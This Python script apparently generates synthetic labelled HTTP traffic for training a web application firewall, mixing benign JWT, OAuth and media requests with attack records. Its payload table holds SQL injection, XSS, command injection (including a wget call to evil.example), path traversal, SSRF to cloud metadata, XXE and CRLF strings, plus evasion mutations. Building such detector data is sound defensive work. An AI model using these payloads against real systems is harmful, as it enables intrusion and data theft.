"""JWT-safe internet traffic generator for SOVA-WAF.

Benign records include Bearer JWTs, cookies, OAuth, YouTube/CDN URLs, and REST/GraphQL.
Attacks live in query/body payloads, never as "this JWT looks weird."
"""
from __future__ import annotations

import base64
import hashlib
import json
import random
import string
from pathlib import Path
from typing import Any
from urllib.parse import quote, urlencode

YOUTUBE_WATCH = "https://www.youtube.com/watch?v=6C-xmYnZ_Rc"

ATTACK_FAMILIES = (
    "sqli",
    "xss",
    "cmdi",
    "traversal",
    "ssrf",
    "xxe",
    "ssti",
    "crlf",
    "malformed",
)

BENIGN_TEMPLATES = (
    "youtube_watch",
    "youtube_embed",
    "googlevideo_media",
    "github_nav",
    "wikipedia",
    "search_query",
    "double_encoded_search",
    "jwt_api_get",
    "jwt_refresh",
    "oauth_callback",
    "cors_preflight",
    "rest_json",
    "graphql_benign",
    "file_metadata",
    "pagination",
    "login_form",
    "cdn_static",
)

JWT_HEADER = base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode().rstrip("=")


def _jwt(rng: random.Random, sub: str = "user") -> str:
    payload = {
        "sub": sub,
        "iat": 1700000000 + rng.randint(0, 80_000_000),
        "exp": 1900000000,
        "scope": "read write",
        "iss": "https://auth.example.com",
    }
    body = base64.urlsafe_b64encode(json.dumps(payload, separators=(",", ":")).encode()).decode().rstrip("=")
    sig = base64.urlsafe_b64encode(hashlib.sha256(f"{JWT_HEADER}.{body}".encode()).digest()).decode().rstrip("=")
    return f"{JWT_HEADER}.{body}.{sig}"


def _cookie(rng: random.Random) -> str:
    sid = "".join(rng.choice(string.ascii_letters + string.digits) for _ in range(32))
    csrf = hashlib.sha256(sid.encode()).hexdigest()[:24]
    return f"session={sid}; csrf={csrf}; Path=/; HttpOnly"


def _ua(rng: random.Random) -> str:
    return rng.choice(
        [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/122.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_3) AppleWebKit/605.1.15 Version/17.3 Safari/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
        ]
    )


def _rec(
    *,
    method: str,
    url: str,
    path: str,
    query: str,
    headers: dict[str, str],
    body: str,
    label: str,
    family: str,
    template: str,
    mutated: bool = False,
) -> dict[str, Any]:
    return {
        "method": method,
        "url": url,
        "path": path,
        "query": query,
        "headers": headers,
        "body": body,
        "label": label,
        "family": family,
        "template": template,
        "mutated": mutated,
    }


def _benign_headers(rng: random.Random, with_jwt: bool = False, extra: dict[str, str] | None = None) -> dict[str, str]:
    h = {
        "user-agent": _ua(rng),
        "accept": "text/html,application/json;q=0.9,*/*;q=0.8",
        "accept-language": "en-US,en;q=0.9",
        "cookie": _cookie(rng),
        "origin": rng.choice(
            ["https://www.youtube.com", "https://github.com", "https://app.example.com", "https://www.wikipedia.org"]
        ),
        "referer": rng.choice(
            [
                "https://www.youtube.com/",
                "https://www.google.com/",
                "https://github.com/",
                "https://app.example.com/dashboard",
            ]
        ),
    }
    if with_jwt:
        h["authorization"] = f"Bearer {_jwt(rng)}"
        h["x-csrf-token"] = hashlib.md5(str(rng.random()).encode()).hexdigest()
        h["x-api-key"] = "ak_" + "".join(rng.choice(string.ascii_lowercase + string.digits) for _ in range(24))
    if extra:
        h.update(extra)
    return h


def generate_benign(n: int, rng: random.Random) -> list[dict[str, Any]]:
    out: list[dict[str, Any]] = []
    video_ids = ["6C-xmYnZ_Rc", "dQw4w9WgXcQ", "jNQXAC9IVRw", "M7lc1UVf-VE", "kJQP7kiw5Fk"]
    makers = [
        "youtube_watch",
        "youtube_embed",
        "googlevideo_media",
        "github_nav",
        "wikipedia",
        "search_query",
        "double_encoded_search",
        "jwt_api_get",
        "jwt_refresh",
        "oauth_callback",
        "cors_preflight",
        "rest_json",
        "graphql_benign",
        "file_metadata",
        "pagination",
        "login_form",
        "cdn_static",
    ]
    # Guarantee the exact YouTube URL appears many times.
    for i in range(max(20, n // 80)):
        out.append(
            _rec(
                method="GET",
                url=YOUTUBE_WATCH,
                path="/watch",
                query="v=6C-xmYnZ_Rc",
                headers=_benign_headers(rng),
                body="",
                label="benign",
                family="media_nav",
                template="youtube_watch",
            )
        )
    while len(out) < n:
        t = makers[len(out) % len(makers)]
        if t == "youtube_watch":
            vid = rng.choice(video_ids)
            q = urlencode({"v": vid, "si": rng.choice(["", "abc12def"]) or None}) if rng.random() > 0.3 else f"v={vid}"
            q = q.replace("si=None&", "").replace("&si=None", "").replace("si=None", f"v={vid}")
            if "v=" not in q:
                q = f"v={vid}"
            out.append(
                _rec(
                    method="GET",
                    url=f"https://www.youtube.com/watch?{q}",
                    path="/watch",
                    query=q,
                    headers=_benign_headers(rng),
                    body="",
                    label="benign",
                    family="media_nav",
                    template=t,
                )
            )
        elif t == "youtube_embed":
            vid = rng.choice(video_ids)
            out.append(
                _rec(
                    method="GET",
                    url=f"https://www.youtube.com/embed/{vid}?autoplay=0",
                    path=f"/embed/{vid}",
                    query="autoplay=0",
                    headers=_benign_headers(rng),
                    body="",
                    label="benign",
                    family="media_nav",
                    template=t,
                )
            )
        elif t == "googlevideo_media":
            q = urlencode(
                {
                    "expire": str(1900000000 + rng.randint(0, 99999)),
                    "ei": "".join(rng.choice(string.ascii_letters) for _ in range(12)),
                    "ip": "203.0.113." + str(rng.randint(1, 250)),
                    "id": "o-" + "".join(rng.choice(string.ascii_letters + string.digits) for _ in range(16)),
                    "aitags": "133,134,160",
                    "source": "youtube",
                    "requiressl": "yes",
                    "range": f"0-{rng.randint(100000, 9000000)}",
                }
            )
            out.append(
                _rec(
                    method="GET",
                    url=f"https://rr2---sn-abc.googlevideo.com/videoplayback?{q}",
                    path="/videoplayback",
                    query=q,
                    headers=_benign_headers(rng, extra={"range": "bytes=0-1048575"}),
                    body="",
                    label="benign",
                    family="media_nav",
                    template=t,
                )
            )
        elif t == "github_nav":
            path = rng.choice(["/microsoft/vscode", "/torvalds/linux", "/facebook/react", "/explore"])
            out.append(
                _rec(
                    method="GET",
                    url=f"https://github.com{path}",
                    path=path,
                    query="",
                    headers=_benign_headers(rng, with_jwt=rng.random() < 0.2),
                    body="",
                    label="benign",
                    family="nav",
                    template=t,
                )
            )
        elif t == "wikipedia":
            page = rng.choice(["Web_application_firewall", "JSON_Web_Token", "YouTube", "OAuth"])
            out.append(
                _rec(
                    method="GET",
                    url=f"https://en.wikipedia.org/wiki/{page}",
                    path=f"/wiki/{page}",
                    query="",
                    headers=_benign_headers(rng),
                    body="",
                    label="benign",
                    family="nav",
                    template=t,
                )
            )
        elif t == "search_query":
            q = urlencode({"q": rng.choice(["laptops", "AT&T store", "oauth jwt tutorial", "weather delhi"])})
            out.append(
                _rec(
                    method="GET",
                    url=f"https://www.google.com/search?{q}",
                    path="/search",
                    query=q,
                    headers=_benign_headers(rng),
                    body="",
                    label="benign",
                    family="search",
                    template=t,
                )
            )
        elif t == "double_encoded_search":
            # Legitimate double-encoded ampersand (the old FP case).
            q = "q=AT%2526T+store&page=" + str(rng.randint(1, 9))
            out.append(
                _rec(
                    method="GET",
                    url=f"https://shop.example.com/search?{q}",
                    path="/search",
                    query=q,
                    headers=_benign_headers(rng),
                    body="",
                    label="benign",
                    family="search",
                    template=t,
                )
            )
        elif t == "jwt_api_get":
            path = rng.choice(["/api/v1/me", "/api/v1/orders", "/api/users/profile", "/api/reports/summary"])
            token = _jwt(rng)
            out.append(
                _rec(
                    method="GET",
                    url=f"https://api.example.com{path}",
                    path=path,
                    query="include=meta",
                    headers=_benign_headers(rng, with_jwt=True),
                    body="",
                    label="benign",
                    family="auth_api",
                    template=t,
                )
            )
            _ = token
        elif t == "jwt_refresh":
            token = _jwt(rng, sub="refresh")
            body = json.dumps({"refresh_token": token, "grant_type": "refresh_token"})
            out.append(
                _rec(
                    method="POST",
                    url="https://auth.example.com/oauth/token",
                    path="/oauth/token",
                    query="",
                    headers=_benign_headers(
                        rng,
                        with_jwt=True,
                        extra={"content-type": "application/json"},
                    ),
                    body=body,
                    label="benign",
                    family="auth_api",
                    template=t,
                )
            )
        elif t == "oauth_callback":
            q = urlencode(
                {
                    "code": "".join(rng.choice(string.ascii_letters + string.digits) for _ in range(32)),
                    "state": "".join(rng.choice(string.ascii_letters) for _ in range(16)),
                    "scope": "openid profile email",
                }
            )
            out.append(
                _rec(
                    method="GET",
                    url=f"https://app.example.com/oauth/callback?{q}",
                    path="/oauth/callback",
                    query=q,
                    headers=_benign_headers(rng),
                    body="",
                    label="benign",
                    family="auth_api",
                    template=t,
                )
            )
        elif t == "cors_preflight":
            out.append(
                _rec(
                    method="OPTIONS",
                    url="https://api.example.com/api/v1/me",
                    path="/api/v1/me",
                    query="",
                    headers=_benign_headers(
                        rng,
                        extra={
                            "access-control-request-method": "GET",
                            "access-control-request-headers": "authorization,content-type",
                            "origin": "https://app.example.com",
                        },
                    ),
                    body="",
                    label="benign",
                    family="auth_api",
                    template=t,
                )
            )
        elif t == "rest_json":
            body = json.dumps(
                {
                    "name": rng.choice(["Ada", "Lin", "Sam"]),
                    "items": [{"id": rng.randint(1, 9999), "sku": "SKU-" + str(rng.randint(100, 999))}],
                    "note": "please ship to 12 Oak St",
                }
            )
            out.append(
                _rec(
                    method="POST",
                    url="https://api.example.com/api/orders",
                    path="/api/orders",
                    query="",
                    headers=_benign_headers(rng, with_jwt=True, extra={"content-type": "application/json"}),
                    body=body,
                    label="benign",
                    family="json_api",
                    template=t,
                )
            )
        elif t == "graphql_benign":
            body = json.dumps({"query": "query { viewer { id name email } }", "variables": {}})
            out.append(
                _rec(
                    method="POST",
                    url="https://api.example.com/graphql",
                    path="/graphql",
                    query="",
                    headers=_benign_headers(rng, with_jwt=True, extra={"content-type": "application/json"}),
                    body=body,
                    label="benign",
                    family="json_api",
                    template=t,
                )
            )
        elif t == "file_metadata":
            q = urlencode({"file": "report-2024.pdf", "folder": "invoices"})
            out.append(
                _rec(
                    method="GET",
                    url=f"https://files.example.com/files/meta?{q}",
                    path="/files/meta",
                    query=q,
                    headers=_benign_headers(rng, with_jwt=True),
                    body="",
                    label="benign",
                    family="files",
                    template=t,
                )
            )
        elif t == "pagination":
            q = urlencode({"page": rng.randint(1, 40), "category": "laptops", "sort": "price"})
            out.append(
                _rec(
                    method="GET",
                    url=f"https://shop.example.com/products?{q}",
                    path="/products",
                    query=q,
                    headers=_benign_headers(rng),
                    body="",
                    label="benign",
                    family="ecommerce",
                    template=t,
                )
            )
        elif t == "login_form":
            body = urlencode({"username": "ada@example.com", "password": "correct-horse-battery"})
            out.append(
                _rec(
                    method="POST",
                    url="https://app.example.com/auth/login",
                    path="/auth/login",
                    query="",
                    headers=_benign_headers(rng, extra={"content-type": "application/x-www-form-urlencoded"}),
                    body=body,
                    label="benign",
                    family="auth_api",
                    template=t,
                )
            )
        else:  # cdn_static
            path = rng.choice(["/static/app.js", "/assets/main.css", "/fonts/ibm-plex.woff2"])
            out.append(
                _rec(
                    method="GET",
                    url=f"https://cdn.example.com{path}",
                    path=path,
                    query="v=3",
                    headers=_benign_headers(rng),
                    body="",
                    label="benign",
                    family="cdn",
                    template=t,
                )
            )
    return out[:n]


ATTACK_PAYLOADS: dict[str, list[tuple[str, str, str, str]]] = {
    # family: list of (template, method, path, payload_location_value)
    "sqli": [
        ("sqli.or_tautology", "GET", "/login", "username=admin' OR '1'='1"),
        ("sqli.union", "GET", "/products", "id=1 UNION SELECT password FROM users"),
        ("sqli.sleep", "GET", "/item", "id=1; WAITFOR DELAY '0:0:5'--"),
        ("sqli.stacked", "POST", "/admin", "q=1'; DROP TABLE users;--"),
        ("sqli.schema", "GET", "/search", "q=x' AND information_schema.tables--"),
    ],
    "xss": [
        ("xss.script", "GET", "/q", "q=<script>alert(1)</script>"),
        ("xss.img", "GET", "/comment", "q=<img src=x onerror=alert(1)>"),
        ("xss.svgev", "GET", "/profile", "q=<svg/onload=alert(1)>"),
        ("xss.jsurl", "GET", "/redir", "next=javascript:alert(1)"),
    ],
    "cmdi": [
        ("cmdi.chain", "GET", "/ping", "ip=8.8.8.8; cat /etc/passwd"),
        ("cmdi.pipe", "GET", "/lookup", "host=x | whoami"),
        ("cmdi.backticks", "POST", "/exec", '{"cmd": "`id`"}'),
        ("cmdi.dollar", "GET", "/run", "q=$(wget http://evil.example/x)"),
    ],
    "traversal": [
        ("trav.dotdot", "GET", "/download", "file=../../etc/passwd"),
        ("trav.win", "GET", "/download", "file=..\\..\\windows\\win.ini"),
        ("trav.sensitive", "GET", "/files", "path=/etc/shadow"),
    ],
    "ssrf": [
        ("ssrf.metadata", "GET", "/fetch", "url=http://169.254.169.254/latest/meta-data/"),
        ("ssrf.file", "GET", "/proxy", "url=file:///etc/passwd"),
        ("ssrf.local", "GET", "/hook", "url=http://127.0.0.1:2375/containers/json"),
    ],
    "xxe": [
        ("xxe.entity", "POST", "/xml", '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><x>&xxe;</x>'),
        ("xxe.expect", "POST", "/xml", '<!ENTITY xxe SYSTEM "expect://id">'),
    ],
    "ssti": [
        ("ssti.jinja", "GET", "/render", "name={{7*7}}"),
        ("ssti.twig", "GET", "/page", "q={{config.items()}}"),
        ("ssti.freemarker", "GET", "/view", "q=${7*7}"),
    ],
    "crlf": [
        ("crlf.header", "GET", "/r", "q=x%0d%0aSet-Cookie:%20x=1"),
        ("crlf.split", "GET", "/go", "next=ok%0d%0aLocation:%20http://evil.example"),
    ],
    "malformed": [
        ("mal.null", "GET", "/x", "q=aaa%00.txt"),
        ("mal.oversize", "POST", "/upload", "A" * 4000 + "<script>"),
    ],
}


def mutate(payload: str, rng: random.Random, ratio: float = 0.30) -> tuple[str, bool]:
    if rng.random() >= ratio:
        return payload, False
    strat = rng.choice(["url", "double", "case", "comment", "hex", "ws"])
    if strat == "url":
        return quote(payload, safe=""), True
    if strat == "double":
        return quote(quote(payload, safe=""), safe=""), True
    if strat == "case":
        return "".join(c.upper() if rng.random() > 0.5 else c.lower() for c in payload), True
    if strat == "comment":
        return payload.replace(" ", "/**/"), True
    if strat == "hex":
        return "".join(f"\\x{ord(c):02x}" if c in "'\"<>" else c for c in payload), True
    return payload.replace(" ", rng.choice(["%09", "%0b", "+"])), True


def generate_attacks(n: int, rng: random.Random, holdout_family: str = "crlf_mutated", mutation_ratio: float = 0.30) -> list[dict[str, Any]]:
    out: list[dict[str, Any]] = []
    families = list(ATTACK_FAMILIES)
    i = 0
    while len(out) < n:
        fam = families[i % len(families)]
        i += 1
        tmpl, method, path, raw = rng.choice(ATTACK_PAYLOADS[fam])
        payload, mutated = mutate(raw, rng, mutation_ratio)
        family = fam
        template = tmpl
        if fam == "crlf" and mutated:
            family = "crlf_mutated"
            template = "crlf.mutated"
        if method == "POST" and (payload.startswith("{") or payload.startswith("<")):
            query = ""
            body = payload
            url = f"https://victim.example.com{path}"
        elif method == "POST":
            query = ""
            body = payload if "=" in payload else f"q={payload}"
            url = f"https://victim.example.com{path}"
        else:
            query = payload if "=" in payload else f"q={payload}"
            body = ""
            url = f"https://victim.example.com{path}?{query}"
        headers = _benign_headers(rng, with_jwt=rng.random() < 0.15)
        if method == "POST":
            headers["content-type"] = "application/json" if body.startswith("{") else "text/xml" if body.startswith("<") else "application/x-www-form-urlencoded"
        out.append(
            _rec(
                method=method,
                url=url,
                path=path,
                query=query,
                headers=headers,
                body=body,
                label="attack",
                family=family,
                template=template,
                mutated=mutated,
            )
        )
    return out[:n]


def _write_jsonl(path: Path, rows: list[dict[str, Any]]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", encoding="utf-8") as f:
        for r in rows:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")


def split_templates(records: list[dict[str, Any]], train_r: float, val_r: float, seed: int) -> dict[str, str]:
    templates = sorted({r["template"] for r in records})
    rng = random.Random(seed)
    rng.shuffle(templates)
    n = len(templates)
    n_train = max(1, int(n * train_r))
    n_val = max(1, int(n * val_r))
    mapping: dict[str, str] = {}
    for i, t in enumerate(templates):
        if i < n_train:
            mapping[t] = "train"
        elif i < n_train + n_val:
            mapping[t] = "val"
        else:
            mapping[t] = "test"
    return mapping


def generate(
    n_benign: int = 4000,
    n_attack: int = 2000,
    mutation_ratio: float = 0.30,
    seed: int = 42,
    output_dir: Path | str | None = None,
    fast: bool = True,
    holdout_family: str = "crlf_mutated",
    train_ratio: float = 0.70,
    val_ratio: float = 0.12,
) -> tuple[int, int]:
    if not 0 <= mutation_ratio <= 1:
        raise ValueError("mutation_ratio must be between zero and one")
    rng = random.Random(seed)
    benign = generate_benign(n_benign, rng)
    attacks = generate_attacks(n_attack, rng, holdout_family=holdout_family, mutation_ratio=mutation_ratio)
    all_recs = benign + attacks
    tpl_split = split_templates([r for r in all_recs if r["family"] != holdout_family], train_ratio, val_ratio, seed)
    out = Path(output_dir) if output_dir else Path("data/raw")
    out.mkdir(parents=True, exist_ok=True)
    _write_jsonl(out / "benign.jsonl", benign)
    _write_jsonl(out / "attacks.jsonl", attacks)
    # Hard-negative eval set
    hard = [r for r in benign if r["template"] in ("youtube_watch", "jwt_api_get", "double_encoded_search", "jwt_refresh", "oauth_callback")]
    _write_jsonl(out / "hard_negatives.jsonl", hard[: max(200, len(hard))])
    split_map = {
        "template_split": tpl_split,
        "holdout_family": holdout_family,
        "fast": fast,
        "n_benign": len(benign),
        "n_attack": len(attacks),
    }
    (out.parent / "normalized").mkdir(parents=True, exist_ok=True)
    (out.parent / "normalized" / "split_map.json").write_text(json.dumps(split_map, indent=2), encoding="utf-8")
    return len(benign), len(attacks)


def main() -> None:
    import argparse

    p = argparse.ArgumentParser()
    p.add_argument("--benign", type=int, default=4000)
    p.add_argument("--attack", type=int, default=2000)
    p.add_argument("--out", default="data/raw")
    p.add_argument("--seed", type=int, default=42)
    args = p.parse_args()
    b, a = generate(n_benign=args.benign, n_attack=args.attack, seed=args.seed, output_dir=args.out)
    print(f"Wrote {b} benign + {a} attack records to {args.out}")


if __name__ == "__main__":
    main()
